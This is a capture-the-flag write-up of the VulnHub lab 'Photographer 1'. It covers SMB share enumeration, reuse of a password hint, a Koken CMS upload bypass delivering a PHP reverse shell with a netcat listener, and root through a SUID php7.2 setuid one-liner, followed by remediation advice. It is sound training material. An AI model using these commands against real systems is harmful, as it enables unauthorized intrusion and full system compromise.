# Photographer 1

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Date Solved** | 2026-12-15 |
| **Techniques** | Enumeration, File Upload, Web Shell, Reverse Shell, Privilege Escalation, Credential Reuse |
| **Tools** | nmap, gobuster, smbmap, smbclient, Burp Suite, curl, netcat |

> **Photographer 1** (VulnHub, Linux) — a web + SMB box. An anonymous Samba share handed me a developer's email with a password hint; those credentials logged into the Koken CMS on port 8000, where an authenticated image-upload bypass ([Exploit-DB 48706](https://www.exploit-db.com/exploits/48706), filename/content-type tampered in Burp) dropped a PHP reverse shell as www-data. Root was a one-liner: `php7.2` carried the SUID bit, so the [GTFOBins](https://gtfobins.github.io/) `posix_setuid(0)` trick gave an instant root shell.

## Target & scope

- **Target:** `192.168.56.253` (VirtualBox host-only network; VulnHub Photographer 1).
- **Goal:** get root. Black-box, single host.

## Enumeration

```bash
nmap -sS -sV -p- 192.168.56.253
```

```txt
80/tcp   open  http        Apache httpd 2.4.18 ((Ubuntu))
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
8000/tcp open  http        Apache httpd 2.4.18 ((Ubuntu))
```

Port 80 is a static portfolio. The targets are Samba and Koken CMS on port 8000.

## SMB — anonymous share → credential hint

```bash
smbmap -H 192.168.56.253
smbclient //192.168.56.253/sambashare
smb: \> get mailsent.txt
```

```txt
From: Agi Clarence <agi@photographer.com>
To: Daisa Ahomi <daisa@photographer.com>
Subject: To Do - Daisa Website's

Don't forget your secret, my babygirl ;)
```

Email: `daisa@photographer.com`, password hint: **babygirl**.

## Exploitation — Koken CMS authenticated upload → reverse shell

Koken 0.22.24 has an authenticated arbitrary-file-upload RCE ([Exploit-DB 48706](https://www.exploit-db.com/exploits/48706)):

1. Upload a PHP reverse shell named `image.php.jpg`.
2. Intercept in **Burp** and tamper so the stored file keeps a `.php` extension.
3. Start listener, request the uploaded file:

```bash
nc -lvnp 4444
```

Shell as **www-data**. TTY upgrade with `python -c 'import pty;pty.spawn("/bin/bash")'`.

## Privilege escalation — SUID php7.2

```bash
find / -perm -4000 -type f 2>/dev/null
# /usr/bin/php7.2
```

```bash
/usr/bin/php7.2 -r 'posix_setuid(0); system("/bin/sh -i");'
```

Root.

## Proof

The one-liner drops to a shell as uid 0. The flag is under `/root/`.

## Remediation

- Don't expose anonymous, readable Samba shares containing internal files.
- Keep passwords off shared files.
- Patch Koken and enforce a real upload allowlist.
- Remove the SUID bit from interpreters like `php7.2`.

## Lessons & what I looked up

- **Enumerate SMB early.** A null session gave a readable share with the credential hint.
- **Guess from context.** "babygirl" was in the mail.
- **SUID interpreters are instant root.** Same SUID-[GTFOBins](https://gtfobins.github.io/) vector as nmap/find, just a new binary.

---

Related: Concept: Insecure File Upload · Concept: Shells (Bind, Reverse & Listeners) · Concept: Linux Privilege Escalation
